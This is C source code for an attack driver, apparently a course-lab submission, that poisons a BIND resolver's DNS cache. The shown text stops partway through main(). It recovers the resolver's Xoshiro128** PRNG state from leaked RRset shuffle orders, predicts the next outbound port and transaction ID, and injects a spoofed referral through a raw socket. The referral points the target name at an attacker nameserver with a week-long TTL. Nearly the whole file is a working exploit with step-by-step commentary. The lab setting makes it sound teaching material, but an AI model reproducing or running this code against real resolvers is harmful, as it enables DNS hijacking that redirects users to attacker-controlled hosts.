/*
 * attacker_client.c — attack driver for the Ex2 RRset cache-poisoning.
 *
 * Flow:
 *   0. Warmup: one "w1.<target>" query primes the delegation chain and
 *      negatively caches the query-name-minimization NS lookup, so the
 *      trigger later produces exactly ONE outbound resolver query.
 *   1. Five reads of the 23-record leak RRset (fetched from attacker-ns
 *      once; subsequent reads are cache hits re-shuffled with fresh
 *      PRNG outputs).
 *   2. From 4 responses recover 4 consecutive 32-bit PRNG outputs:
 *      invert BIND's single-r Fisher-Yates variant to get r mod m
 *      (m = 23..1), CRT over the maximal prime powers -> r, then
 *      invert r = rotl(s0*5,7)*9 -> s0.
 *   3. Rebuild the full Xoshiro128** state from the 4 consecutive s0
 *      values with the XOR/rotation identities from class (deliberately
 *      NOT GF(2) linear algebra, NOT the RRset-ANY variant — both are
 *      forbidden by the exercise).
 *   4. Sync: the 5th read's permutation must match the state's local
 *      prediction; this locks us onto the live PRNG state.
 *   5. Predict the resolver's next outbound UDP source port and TXID,
 *      fire the Kaminsky trigger (target name, unassigned QTYPE 0xFF00
 *      — approved in the forum thread "Using an Unassigned DNS QTYPE to
 *      Trigger a Lookup"; forces an upstream lookup even if a genuine A
 *      were already cached, and a lost race caches no legitimate
 *      record), wait 20 ms, then send ONE spoofed referral impersonating
 *      victim-ns (sport 53, predicted TXID/dport). The resolver caches
 *      the malicious NS + glue, follows the delegation to attacker-ns,
 *      and gets the forged A record. Cache poisoned.
 *
 * Deadline: the assignment enforces a hard 30-second limit. Every
 * blocking receive waits at most min(per-attempt timeout, seconds left
 * before the deadline), so no retry schedule can overrun the limit.
 *
 * Compile (inside the attacker-client container):
 *   gcc -Wall -Wextra -Werror -Wconversion attacker_client.c \
 *       -lnet -lpcap -o attacker_client
 *
 * Run with no arguments. Prints nothing. Exits 0 even on failure (the
 * submission rules mandate exit code 0; failed attempts are abandoned
 * silently).
 */

#include <arpa/inet.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

typedef uint8_t  u8;
typedef uint16_t u16;
typedef uint32_t u32;
typedef uint64_t u64;

/* ------------------------------------------------------------------ */
/* Constants                                                          */
/* ------------------------------------------------------------------ */

/* Lab topology (exercise doc p.4; fixed for the whole assignment). */
static const u8 RESOLVER_IP[4]    = { 192u, 168u, 1u, 203u };
static const u8 VICTIM_NS_IP[4]   = { 192u, 168u, 1u, 205u };
static const u8 ATTACKER_NS_IP[4] = { 192u, 168u, 1u, 201u };

#define RESOLVER_PORT     53u   /* resolver listens on 53               */
#define NS_SRC_PORT       53u   /* authoritative answers come FROM 53   */

/*
 * ALL resolver-facing queries leave from this fixed source port, so the
 * resolver maps every exchange onto the same worker thread — hence the
 * same PRNG instance (one PRNG instance per thread).
 */
#define CLIENT_PORT       40000u

/*
 * MUST MATCH attacker_server.c: RRset size and address pattern. 23 is
 * the minimal N whose maximal-prime-power CRT product reaches 2^32. All
 * 23 IPs share the first three octets and differ only in the last, so
 * BIND's bytewise-lexicographic internal order equals ascending last
 * octet — the canonical order is trivially known to both files.
 */
#define RRSET_N           23u
#define RRSET_IP_B0       10u
#define RRSET_IP_B1       77u
#define RRSET_IP_B2       0u

#define LEAK_NAME         "leak.attacker.cybercourse.example.com"
#define SELF_NS_NAME      "ns.attacker.cybercourse.example.com"
#define ROOT_SUFFIX       "cybercourse.example.com"

/*
 * Unassigned QTYPE for the trigger. 0xFF00 has no assigned DNS record
 * type, so it never collides with cached data and forces an upstream
 * lookup for the target name itself. Approved by the course staff in
 * the forum; the full rationale goes into explanation.txt.
 */
#define UNASSIGNED_QTYPE  0xFF00u

/* Linux ephemeral range BIND draws the outbound port from. */
#define MIN_PORT          32768u
#define PORT_SPAN         28232u /* 60999 - 32768 + 1 */

/*
 * Empirical toggle (verified in the lab with Wireshark): which PRNG
 * output the resolver draws first for an outbound query — the TXID and
 * source port are two separate outputs (confirmed in the forum), only
 * their order had to be observed. Flip to 0 if TXID is drawn first.
 */
#define PORT_DRAWN_FIRST  1

/* High TTL (forum: "some high value") — one week. */
#define RR_TTL            604800u

#define SPOOF_DELAY_US    20000u /* 20 ms between trigger and spoof       */
#define RECV_TIMEOUT_SEC  2u     /* per-receive cap inside the deadline   */
#define LEAK_ROUNDS       5u     /* 4 for state + 1 for sync              */
#define CYCLES_MAX        3u     /* whole-cycle retries before giving up  */
#define ROUND_RETRIES     5u     /* retries per leak round                */
#define DEADLINE_SEC      25u    /* hard bound on ALL blocking operations */

#define QTYPE_A           1u
#define QCLASS_IN         1u
#define DNS_FLAG_QR       0x8000u
#define DNS_FLAG_RD       0x0100u
#define IPPROTO_UDP_C     17u    /* IP protocol number for UDP            */

#define MAX_NAME_WIRE     255u

/* ------------------------------------------------------------------ */
/* Byte helpers                                                       */
/* ------------------------------------------------------------------ */

static u16 rd_u16(const u8 *p)
{
    return (u16)(((u16)p[0] << 8) | (u16)p[1]);
}

static void put_u16(u8 *p, u16 v)
{
    p[0] = (u8)(v >> 8);
    p[1] = (u8)(v & 0xFFu);
}

static void put_u32(u8 *p, u32 v)
{
    p[0] = (u8)(v >> 24);
    p[1] = (u8)((v >> 16) & 0xFFu);
    p[2] = (u8)((v >> 8) & 0xFFu);
    p[3] = (u8)(v & 0xFFu);
}

static u32 rotl32(u32 x, unsigned n)
{
    return (u32)((x << n) | (x >> (32u - n)));
}

static u32 rotr32(u32 x, unsigned n)
{
    return (u32)((x >> n) | (x << (32u - n)));
}

/* Encode a dotted name as DNS labels. Returns the new offset. */
static size_t encode_name(u8 *buf, size_t off, const char *s)
{
    while (*s != '\0') {
        const char *dot = strchr(s, '.');
        size_t lab = (dot != NULL) ? (size_t)(dot - s) : strlen(s);
        buf[off] = (u8)lab;
        off++;
        memcpy(buf + off, s, lab);
        off += lab;
        s += lab;
        if (*s == '.') {
            s++;
        }
    }
    buf[off] = 0u; /* root label */
    return off + 1u;
}

/*
 * Internet checksum accumulator: folds an initial sum (e.g. the UDP
 * pseudo-header) with len bytes. Implemented here in our own code as
 * required — the checksum logic must be visible in the submitted C file.
 */
static u16 checksum_finish(u32 sum, const u8 *data, size_t len)
{
    size_t i;

    for (i = 0u; i + 1u < len; i += 2u) {
        sum += ((u32)data[i] << 8) | (u32)data[i + 1u];
    }
    if ((len & 1u) != 0u) {
        sum += (u32)data[len - 1u] << 8;
    }
    while (sum > 0xFFFFu) {
        sum = (sum & 0xFFFFu) + (sum >> 16);
    }
    return (u16)(~sum);
}

/* ------------------------------------------------------------------ */
/* Modular arithmetic                                                 */
/* ------------------------------------------------------------------ */

/*
 * Inverse of an odd constant modulo 2^32 via Newton iteration
 * x <- x*(2 - a*x), doubling the number of correct bits per step
 * (unsigned wrap == arithmetic mod 2^32). Used for the inverses of
 * 9 and 5 in the output-function inversion below.
 */
static u32 inv_odd_mod_2p32(u32 a)
{
    u32 x = 1u; /* valid start for odd a */
    unsigned i;

    for (i = 0u; i < 6u; i++) {
        x = x * (2u - a * x);
    }
    return x;
}

/* ------------------------------------------------------------------ */
/* Shuffle <-> r recovery                                             */
/* ------------------------------------------------------------------ */

/*
 * BIND9's flawed Fisher-Yates variant (doc 4.3.2), forward direction —
 * used to predict a permutation from a known r:
 *   for i in 0..N-1: swap(item[i], item[i + r % (N-i)])
 */
static void simulate_shuffle(u32 r, u32 *out /* [RRSET_N] */)
{
    u32 arr[RRSET_N];
    u32 i;

    for (i = 0u; i < (u32)RRSET_N; i++) {
        arr[i] = i; /* canonical order: ascending last octet */
    }
    for (i = 0u; i < (u32)RRSET_N; i++) {
        u32 k = i + (r % ((u32)RRSET_N - i));
        u32 tmp = arr[i];
        arr[i] = arr[k];
        arr[k] = tmp;
    }
    for (i = 0u; i < (u32)RRSET_N; i++) {
        out[i] = arr[i];
    }
}

/*
 * Inverse of the shuffle (lecture "Finding r"): from the observed
 * permutation perm[pos] = canonical index, replay steps i = 0..N-1 on a
 * working copy starting in canonical order. The element destined for
 * final position i currently sits at some index j >= i, so
 * r % (N-i) == j - i; swap it home (position i is fixed afterwards).
 * Emits rem[m] = r mod m for m = 23..1. Returns 0, or -1 if perm is not
 * a reachable single-r permutation (garbled reply — fail cleanly).
 */
static int extract_remainders(const u32 *perm, u32 *rem /* [RRSET_N+1] */)
{
    u32 cur[RRSET_N];
    u32 i;
    u32 j;

    for (i = 0u; i < (u32)RRSET_N; i++) {
        cur[i] = i;
    }
    for (i = 0u; i < (u32)RRSET_N; i++) {
        u32 hit = 0xFFFFFFFFu;
        for (j = i; j < (u32)RRSET_N; j++) {
            if (cur[j] == perm[i]) {
                hit = j;
                break;
            }
        }
        if (hit == 0xFFFFFFFFu) {
            return -1;
        }
        rem[(u32)RRSET_N - i] = hit - i;
        cur[hit] = cur[i];
        cur[i] = perm[i];
    }
    rem[1u] = 0u; /* r mod 1 */
    return 0;
}

/*
 * CRT reconstruction of r from r mod m over the maximal prime powers
 * {16,9,5,7,11,13,17,19,23} (lecture "Finding r with CRT"). Incremental
 * CRT: with current solution x mod M, fold in x ≡ ri (mod mi) via
 * t = (ri - x) * (M^-1 mod mi) mod mi. Pairwise coprimality holds by
 * construction; final M = 5,354,228,880 > 2^32, so the 32-bit r is
 * unique — no exhaustive search.
 */
static u32 crt_recover(const u32 *rem)
{
    static const u32 MODS[9] = { 16u, 9u, 5u, 7u, 11u, 13u, 17u, 19u, 23u };
    u64 x = 0u;
    u64 m = 1u;
    size_t idx;

    for (idx = 0u; idx < 9u; idx++) {
        u32 mi = MODS[idx];
        u32 ri = rem[mi];
        u64 mm = (u64)mi;
        u64 base = m % mm;
        u64 minv = 0u;
        u64 diff;
        u64 t;
        u64 cand;

        /* Inverse of (M mod mi) mod mi by brute force: mi <= 23. */
        for (cand = 1u; cand < mm; cand++) {
            if (((base * cand) % mm) == 1u) {
                minv = cand;
                break;
            }
        }
        if (minv == 0u) {
            return 0u; /* unreachable for the fixed MODS table */
        }
        diff = ((u64)ri + mm - (x % mm)) % mm;
        t = (diff * minv) % mm;
        x += m * t;
        m *= mm;
    }
    return (u32)x;
}

/* ------------------------------------------------------------------ */
/* Xoshiro128** v1.0 — BIND's generator, verbatim semantics           */
/* ------------------------------------------------------------------ */

/* One step: output = rotl(s0*5,7)*9, then the v1.0 state update. */
static u32 prng_next(u32 *st /* [4] */)
{
    u32 result = rotl32(st[0] * 5u, 7u) * 9u;
    u32 t = st[1] << 9;

    st[2] ^= st[0];
    st[3] ^= st[1];
    st[1] ^= st[2];
    st[0] ^= st[3];
    st[2] ^= t;
    st[3] = rotl32(st[3], 11u);
    return result;
}

/*
 * Invert the output function r = rotl(s0*5,7)*9:
 *   y  = r * 9^-1 = rotl(s0*5,7)
 *   s0 = rotr(y,7) * 5^-1
 * Both odd constants are invertible mod 2^32; a rotation inverts by
 * rotating the other way.
 */
static u32 output_to_s0(u32 r)
{
    static u32 inv9;
    static u32 inv5;
    static int inited;

    if (inited == 0) {
        inv9 = inv_odd_mod_2p32(9u);
        inv5 = inv_odd_mod_2p32(5u);
        inited = 1;
    }
    return rotr32(r * inv9, 7u) * inv5;
}

/*
 * Full state from four consecutive s0 values (class technique — not
 * GF(2) solves), using the update-rule identities:
 *   s3[t+1] = rotl(s0[t] ^ s0[t+1], 11)   (s0' = s0 ^ s3', then rotl 11)
 *   s1[t]   = s3[t] ^ rotr(s3[t+1], 11)   (s3' = rotl(s3 ^ s1, 11))
 *   s2[t]   = s1[t] ^ s1[t+1] ^ s0[t]     (s1' = s1 ^ (s2 ^ s0))
 * s0[0..3] belong to outputs r1..r4; the reconstructed state at t=1 has
 * already produced r2, so three advances position st right after r4.
 */
static void state_from_four_s0(const u32 *s0 /* [4] */, u32 *st /* [4] */)
{
    u32 s3_1 = rotl32(s0[0] ^ s0[1], 11u);
    u32 s3_2 = rotl32(s0[1] ^ s0[2], 11u);
    u32 s3_3 = rotl32(s0[2] ^ s0[3], 11u);
    u32 s1_1 = s3_1 ^ rotr32(s3_2, 11u);
    u32 s1_2 = s3_2 ^ rotr32(s3_3, 11u);
    u32 s2_1 = s1_1 ^ s1_2 ^ s0[1];
    unsigned i;

    st[0] = s0[1];
    st[1] = s1_1;
    st[2] = s2_1;
    st[3] = s3_1;

    for (i = 0u; i < 3u; i++) {
        (void)prng_next(st); /* consume r2, r3, r4 (already observed) */
    }
}

/* ------------------------------------------------------------------ */
/* Honest UDP channel to the resolver                                 */
/* ------------------------------------------------------------------ */

/* Build a standard recursive stub query. */
static size_t build_query(u8 *buf, u16 id, const char *qname, u16 qtype)
{
    size_t off;

    put_u16(buf, id);
    put_u16(buf + 2u, DNS_FLAG_RD);
    put_u16(buf + 4u, 1u);          /* QDCOUNT */
    put_u16(buf + 6u, 0u);
    put_u16(buf + 8u, 0u);
    put_u16(buf + 10u, 0u);
    off = encode_name(buf, 12u, qname);
    put_u16(buf + off, qtype);
    put_u16(buf + off + 2u, QCLASS_IN);
    return off + 4u;
}

/*
 * Receive one datagram, bounded by BOTH the per-attempt timeout and the
 * overall attack deadline: the blocking wait can never outlive the
 * 30-second submission limit. Returns the datagram length (>= 12) or
 * -1 (timeout, socket error, or deadline exhausted).
 */
static ssize_t recv_bounded(int s, u8 *buf, size_t cap, time_t deadline)
{
    time_t now = time(NULL);
    time_t rem = deadline - now;
    struct timeval tv;
    ssize_t n;

    if (rem < (time_t)1) {
        return -1; /* no budget left: give up the receive immediately */
    }
    if (rem > (time_t)RECV_TIMEOUT_SEC) {
        rem = (time_t)RECV_TIMEOUT_SEC;
    }
    tv.tv_sec = (long)rem;
    tv.tv_usec = 0;
    if (setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv)) != 0) {
        return -1; /* cannot bound the wait: refuse to block unbounded */
    }
    n = recvfrom(s, buf, cap, 0, NULL, NULL);
    if (n < (ssize_t)12) {
        return -1; /* timeout elapsed or socket error */
    }
    return n;
}

/*
 * Send one query and wait for the response with the matching TXID.
 * Stray traffic is skipped; every wait is deadline-bounded.
 * Returns the response length or -1 (timeout counts as failure of the
 * round, never reported).
 */
static ssize_t resolve_once(int s, u16 id, const char *qname, u16 qtype,
                            u8 *buf, size_t cap, time_t deadline)
{
    u8 q[300];
    size_t qlen;
    struct sockaddr_in to;

    qlen = build_query(q, id, qname, qtype);
    memset(&to, 0, sizeof(to));
    to.sin_family = AF_INET;
    to.sin_port = htons((uint16_t)RESOLVER_PORT);
    memcpy(&to.sin_addr.s_addr, RESOLVER_IP, 4u);

    if (sendto(s, q, qlen, 0, (struct sockaddr *)&to, sizeof(to))
        != (ssize_t)qlen) {
        return -1;
    }
    for (;;) {
        ssize_t n = recv_bounded(s, buf, cap, deadline);
        if (n < 0) {
            return -1;
        }
        if (rd_u16(buf) == id) {
            return n;
        }
    }
}

/* ------------------------------------------------------------------ */
/* Response parsing                                                   */
/* ------------------------------------------------------------------ */

/*
 * Skip a possibly-compressed name starting at *off; *off ends up just
 * AFTER the name in this message. When the name is terminated by a
 * compression pointer, parsing resumes after the 2 pointer bytes (the
 * pointer is chased only to validate it and detect loops).
 */
static int skip_name(const u8 *m, size_t n, size_t *off)
{
    size_t o = *off;
    size_t end = 0u; /* 0 = no pointer seen yet */
    int jumps = 0;

    for (;;) {
        u8 l;

        if (o >= n) {
            return -1;
        }
        l = m[o];
        if (l == 0u) {
            o++;
            break;
        }
        if ((l & 0xC0u) == 0xC0u) {
            if (o + 1u >= n) {
                return -1;
            }
            if (end == 0u) {
                end = o + 2u; /* resume position: after the pointer */
            }
            o = (size_t)(((u16)(l & 0x3Fu) << 8) | (u16)m[o + 1u]);
            jumps++;
            if (jumps > 32) {
                return -1; /* pointer loop guard */
            }
            continue;
        }
        if ((l & 0xC0u) != 0u) {
            return -1;
        }
        if (o + 1u + (size_t)l > n) {
            return -1;
        }
        o += 1u + (size_t)l;
    }
    *off = (end != 0u) ? end : o;
    return 0;
}

/*
 * Parse a leak RRset response into the observed permutation:
 * perm[pos] = canonical index (last octet - 1) of the A record at wire
 * position pos. Full validation: exactly RRSET_N answers, every RDATA
 * matches the agreed address pattern, every index appears exactly once.
 * Anything malformed fails cleanly so PRNG recovery is never corrupted.
 */
static int parse_leak_perm(const u8 *m, size_t n, u32 *perm /* [RRSET_N] */)
{
    size_t off = 12u;
    u8 seen[RRSET_N];
    u32 pos;

    memset(seen, 0, sizeof(seen));
    if (n < 12u + 5u || rd_u16(m + 6u) != (u16)RRSET_N) {
        return -1; /* ANCOUNT must be exactly RRSET_N */
    }
    if (skip_name(m, n, &off) != 0 || off + 4u > n) {
        return -1;
    }
    off += 4u; /* skip question type+class */

    for (pos = 0u; pos < (u32)RRSET_N; pos++) {
        u16 type;
        u16 rdlen;
        u8 k;

        if (skip_name(m, n, &off) != 0 || off + 10u > n) {
            return -1;
        }
        type = rd_u16(m + off);
        off += 2u;
        off += 2u; /* class (IN) */
        off += 4u; /* TTL — re-shuffled cache hits keep the origin TTL */
        rdlen = rd_u16(m + off);
        off += 2u;
        if (type != (u16)QTYPE_A || rdlen != 4u || off + 4u > n) {
            return -1;
        }
        if (m[off] != (u8)RRSET_IP_B0 || m[off + 1u] != (u8)RRSET_IP_B1 ||
            m[off + 2u] != (u8)RRSET_IP_B2) {
            return -1;
        }
        k = m[off + 3u];
        off += 4u;
        if (k < 1u || k > (u8)RRSET_N || seen[k - 1u] != 0u) {
            return -1;
        }
        seen[k - 1u] = 1u;
        perm[pos] = (u32)k - 1u;
    }
    return 0;
}

/*
 * Cross-check: simulate the forward shuffle with candidate r and require
 * it to reproduce the observed permutation. Catches any remainder/CRT
 * slip before it poisons the state reconstruction.
 */
static int simulate_check(u32 r, const u32 *perm)
{
    u32 sim[RRSET_N];

    simulate_shuffle(r, sim);
    return memcmp(sim, perm, sizeof(sim)) == 0 ? 0 : -1;
}

/*
 * One leak round: query -> validate -> recover full 32-bit r. Also
 * hands back the observed permutation so main can verify the sync
 * prediction LOCALLY (no extra query, no extra PRNG output). Every
 * attempt is preceded by a deadline check.
 */
static int fetch_leak_round(int s, u16 *idctr, u32 *r_out, u32 *perm_out,
                            time_t deadline)
{
    u8 buf[1600];
    u32 perm[RRSET_N];
    u32 rem[RRSET_N + 1u];
    unsigned attempt;

    for (attempt = 0u; attempt < (u32)ROUND_RETRIES; attempt++) {
        ssize_t n;
        u32 r;

        if (time(NULL) >= deadline) {
            return -1; /* out of budget: abandon the round */
        }
        (*idctr)++;
        n = resolve_once(s, *idctr, LEAK_NAME, (u16)QTYPE_A,
                         buf, sizeof(buf), deadline);
        if (n < 0) {
            continue;
        }
        if (parse_leak_perm(buf, (size_t)n, perm) != 0) {
            continue;
        }
        if (extract_remainders(perm, rem) != 0) {
            continue;
        }
        r = crt_recover(rem);
        if (simulate_check(r, perm) != 0) {
            continue; /* CRT result must regenerate the permutation */
        }
        memcpy(perm_out, perm, sizeof(perm));
        *r_out = r;
        return 0;
    }
    return -1;
}

/* ------------------------------------------------------------------ */
/* Spoofing layer                                                     */
/* ------------------------------------------------------------------ */

/*
 * Build the forged DNS referral payload impersonating victim-ns:
 *   header: id = predicted TXID, QR=1, QDCOUNT=1, AN=0, NSCOUNT=1,
 *           ARCOUNT=1 (a classic referral — no AA, as a referral should
 *           not carry it).
 *   question: echoed trigger question (target name, unassigned qtype).
 *   authority: target NS SELF_NS_NAME (uncompressed, ~40 bytes — fine).
 *   additional: glue A SELF_NS_NAME -> attacker-ns, high TTL.
 */
static size_t build_referral(u8 *d, u16 txid, const char *target_name)
{
    size_t off = 12u;

    put_u16(d, txid);
    put_u16(d + 2u, DNS_FLAG_QR); /* response, rcode 0 */
    put_u16(d + 4u, 1u);          /* QDCOUNT */
    put_u16(d + 6u, 0u);          /* ANCOUNT */
    put_u16(d + 8u, 1u);          /* NSCOUNT */
    put_u16(d + 10u, 1u);         /* ARCOUNT */

    off = encode_name(d, off, target_name);
    put_u16(d + off, (u16)UNASSIGNED_QTYPE);
    put_u16(d + off + 2u, (u16)QCLASS_IN);
    off += 4u;

    /* Authority NS record. */
    off = encode_name(d, off, target_name);
    put_u16(d + off, 2u);         /* type NS */
    put_u16(d + off + 2u, (u16)QCLASS_IN);
    put_u32(d + off + 4u, (u32)RR_TTL);
    off += 8u;
    {
        size_t rdstart = off;
        put_u16(d + off, 0u);     /* rdlength placeholder */
        off += 2u;
        off = encode_name(d, off, SELF_NS_NAME);
        put_u16(d + rdstart, (u16)(off - rdstart - 2u));
    }

    /* Additional glue A record for the nameserver. */
    off = encode_name(d, off, SELF_NS_NAME);
    put_u16(d + off, 1u);         /* type A */
    put_u16(d + off + 2u, (u16)QCLASS_IN);
    put_u32(d + off + 4u, (u32)RR_TTL);
    off += 8u;
    put_u16(d + off, 4u);         /* rdlength */
    off += 2u;
    d[off]      = ATTACKER_NS_IP[0];
    d[off + 1u] = ATTACKER_NS_IP[1];
    d[off + 2u] = ATTACKER_NS_IP[2];
    d[off + 3u] = ATTACKER_NS_IP[3];
    return off + 4u;
}

/*
 * Inject the forged packet with a raw IPv4 socket (IP_HDRINCL): the
 * buffer STARTS with the IPv4 header (offset 0); the kernel adds L2.
 * Layout: IP at 0..19, UDP at 20..27, DNS payload at 28....
 *   IP  : src victim-ns (192.168.1.205), dst resolver (192.168.1.203),
 *         DF set, TTL 64, proto UDP, header checksum ours.
 *   UDP : src port 53 (as the genuine answer would have), dst port =
 *         the resolver's predicted outbound port, UDP checksum over the
 *         pseudo-header, never zero (0x0000 means "unset", so a computed
 *         zero is transmitted as 0xFFFF).
 * The DNS payload's TXID is the predicted one.
 */
static int send_spoof(int raw, u16 txid, u16 dstport, const char *target_name)
{
    u8 pkt[1500];
    size_t dnslen;
    size_t udplen;
    u16 ipcsum;
    u16 udpcs;
    u32 sum;
    struct sockaddr_in to;
    u8 ph[12];

    dnslen = build_referral(pkt + 28u, txid, target_name);
    udplen = 8u + dnslen;

    /* --- UDP header: offsets 20..27 --------------------------------- */
    put_u16(pkt + 20u, (u16)NS_SRC_PORT);
    put_u16(pkt + 22u, dstport);
    put_u16(pkt + 24u, (u16)udplen);
    put_u16(pkt + 26u, 0u);               /* checksum placeholder */

    /* --- IPv4 header: offsets 0..19 --------------------------------- */
    pkt[0] = 0x45u;                       /* version 4, IHL 5 */
    pkt[1] = 0x00u;                       /* TOS */
    put_u16(pkt + 2u, (u16)(20u + udplen)); /* total length */
    put_u16(pkt + 4u, txid);              /* IP ID (unchecked by receiver) */
    pkt[6] = 0x40u;                       /* flags: DF */
    pkt[7] = 0x00u;                       /* fragment offset: 0 */
    pkt[8] = 64u;                         /* TTL */
    pkt[9] = (u8)IPPROTO_UDP_C;           /* protocol: UDP */
    put_u16(pkt + 10u, 0u);               /* header checksum placeholder */
    memcpy(pkt + 12u, VICTIM_NS_IP, 4u);  /* source address */
    memcpy(pkt + 16u, RESOLVER_IP, 4u);   /* destination address */

    ipcsum = checksum_finish(0u, pkt, 20u);
    put_u16(pkt + 10u, ipcsum);

    /* --- UDP checksum: pseudo-header + UDP segment ------------------ */
    memcpy(ph, VICTIM_NS_IP, 4u);
    memcpy(ph + 4u, RESOLVER_IP, 4u);
    ph[8] = 0u;                           /* zero pad */
    ph[9] = (u8)IPPROTO_UDP_C;
    put_u16(ph + 10u, (u16)udplen);
    sum = ((u32)ph[0] << 8) | (u32)ph[1];
    sum += ((u32)ph[2] << 8) | (u32)ph[3];
    sum += ((u32)ph[4] << 8) | (u32)ph[5];
    sum += ((u32)ph[6] << 8) | (u32)ph[7];
    sum += ((u32)ph[8] << 8) | (u32)ph[9];
    sum += ((u32)ph[10] << 8) | (u32)ph[11];
    udpcs = checksum_finish(sum, pkt + 20u, udplen);
    if (udpcs == 0u) {
        udpcs = 0xFFFFu; /* zero is reserved for "no checksum" */
    }
    put_u16(pkt + 26u, udpcs);

    memset(&to, 0, sizeof(to));
    to.sin_family = AF_INET;
    to.sin_port = htons((uint16_t)RESOLVER_PORT);
    memcpy(&to.sin_addr.s_addr, RESOLVER_IP, 4u);

    return sendto(raw, pkt, 20u + udplen, 0,
                  (struct sockaddr *)&to, sizeof(to))
               == (ssize_t)(20u + udplen) ? 0 : -1;
}

/* ------------------------------------------------------------------ */
/* Predict helpers                                                    */
/* ------------------------------------------------------------------ */

/* Map a PRNG output to an outbound UDP source port (uniform scaling). */
static u16 output_to_port(u32 o)
{
    return (u16)((u32)MIN_PORT +
                 (u32)(((u64)o * (u64)PORT_SPAN) >> 32));
}

/* ------------------------------------------------------------------ */
/* Warmup                                                             */
/* ------------------------------------------------------------------ */

/*
 * Best-effort, idempotent cache preparation — ONE query only:
 *   A? "w1." + target
 * Resolving it walks the minimization chain, which caches everything we
 * need and nothing we must avoid:
 *   - NS?zone -> root: caches the zone delegation (so the trigger
 *     reaches victim-ns with no extra lookups),
 *   - NS?target -> victim-ns NODATA: negative-cached, suppressing this
 *     lookup during the attack window (the lecture's anti-minimization
 *     trick),
 *   - A?w1.target -> NXDOMAIN: harmless.
 * Crucially, this never caches the genuine A record of the target
 * itself. The attack payload still works if a genuine A were already
 * cached (the unassigned QTYPE forces the upstream lookup) — it just
 * wouldn't be the cache-empty success path the automation tests.
 * Failures here are tolerated: the sync phase absorbs any deviation.
 */
static void do_warmup(int s, u16 *idctr, const char *target_name,
                      time_t deadline)
{
    static const char WARMUP_PREFIX[] = "w1.";
    char sub[MAX_NAME_WIRE + 1u];
    u8 buf[1600];
    size_t tlen = strlen(target_name);

    if (tlen + sizeof(WARMUP_PREFIX) > sizeof(sub)) {
        return;
    }
    memcpy(sub, WARMUP_PREFIX, sizeof(WARMUP_PREFIX) - 1u);
    memcpy(sub + sizeof(WARMUP_PREFIX) - 1u, target_name, tlen + 1u);

    (*idctr)++;
    (void)resolve_once(s, *idctr, sub, (u16)QTYPE_A, buf, sizeof(buf),
                       deadline);
}

/* ------------------------------------------------------------------ */
/* main — the orchestrating state machine                             */
/* ------------------------------------------------------------------ */

int main(void)
{
    const char *tz;
    const char *tl;
    char target_name[MAX_NAME_WIRE + 1u];
    size_t tz_len;
    size_t tl_len;
    int s;
    int raw;
    struct sockaddr_in addr;
    struct timeval tv;
    time_t deadline;
    u16 idctr = 0x1234u; /* our own arbitrary query TXIDs */
    u32 cycle;

    /*
     * Attack target from the environment (never hardcoded; automated
     * tests inject different values). Guaranteed present per the forum,
     * validated defensively anyway.
     */
    tz = getenv("TARGET_ZONE");
    tl = getenv("TARGET_LABEL");
    if (tz == NULL || tl == NULL) {
        return EXIT_FAILURE;
    }
    tz_len = strlen(tz);
    tl_len = strlen(tl);
    if (tz_len == 0u || tl_len == 0u || tz_len > 63u || tl_len > 63u ||
        strchr(tz, '.') != NULL || strchr(tl, '.') != NULL) {
        return EXIT_FAILURE;
    }

    /* target = "<label>.<zone>.cybercourse.example.com" (<= 154 bytes). */
    memcpy(target_name, tl, tl_len);
    target_name[tl_len] = '.';
    memcpy(target_name + tl_len + 1u, tz, tz_len);
    target_name[tl_len + 1u + tz_len] = '.';
    memcpy(target_name + tl_len + 2u + tz_len, ROOT_SUFFIX,
           strlen(ROOT_SUFFIX) + 1u);

    /* Honest socket: fixed source port pins the worker thread. */
    s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) {
        return EXIT_FAILURE;
    }
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = htonl(INADDR_ANY);
    addr.sin_port = htons((uint16_t)CLIENT_PORT);
    if (bind(s, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        close(s);
        return EXIT_FAILURE;
    }
    tv.tv_sec = (long)RECV_TIMEOUT_SEC;
    tv.tv_usec = 0;
    if (setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv)) != 0) {
        close(s);
        return EXIT_FAILURE;
    }

    /* Raw socket for the single spoofed packet. */
    raw = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (raw < 0) {
        close(s);
        return EXIT_FAILURE;
    }
    {
        int one = 1;
        if (setsockopt(raw, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) != 0) {
            close(raw);
            close(s);
            return EXIT_FAILURE;
        }
    }

    deadline = time(NULL) + (time_t)DEADLINE_SEC;

    do_warmup(s, &idctr, target_name, deadline);

    for (cycle = 0u; cycle < (u32)CYCLES_MAX; cycle++) {
        u32 rs[LEAK_ROUNDS];
        u32 perms[LEAK_ROUNDS][RRSET_N];
        u32 s0s[LEAK_ROUNDS];
        u32 st[4];
        u32 pred_perm[RRSET_N];
        unsigned got;
        u32 r_sync;
        u32 o_port;
        u32 o_txid;
        u16 port;
        u16 txid;

        if (time(NULL) >= deadline) {
            break;
        }

        /* Phase 2: gather LEAK_ROUNDS consecutive cached-RRset outputs;
         * each cache hit consumes exactly one shuffle output. */
        for (got = 0u; got < (u32)LEAK_ROUNDS; got++) {
            if (fetch_leak_round(s, &idctr, &rs[got], perms[got],
                                 deadline) != 0) {
                break;
            }
        }
        if (got != (u32)LEAK_ROUNDS || time(NULL) >= deadline) {
            continue; /* retry the whole collection */
        }
        for (got = 0u; got < (u32)LEAK_ROUNDS; got++) {
            s0s[got] = output_to_s0(rs[got]);
        }

        /* Phase 3: full state at t=1, rolled forward to just after the
         * 4th shuffle (outputs r1..r4 consumed during reconstruction). */
        state_from_four_s0(s0s, st);

        /* Phase 4: sync — purely local, no extra query. The 5th shuffle
         * output must match BOTH the recovered s0 AND the exact
         * permutation we observed; two independent checks on the same
         * state. Afterwards st sits right after the 5th shuffle. */
        r_sync = prng_next(st); /* predicted r5 */
        if (output_to_s0(r_sync) != s0s[4u]) {
            continue; /* drifted: restart the cycle with fresh data */
        }
        simulate_shuffle(r_sync, pred_perm);
        if (memcmp(pred_perm, perms[4u], sizeof(pred_perm)) != 0) {
            continue; /* state internally inconsistent */
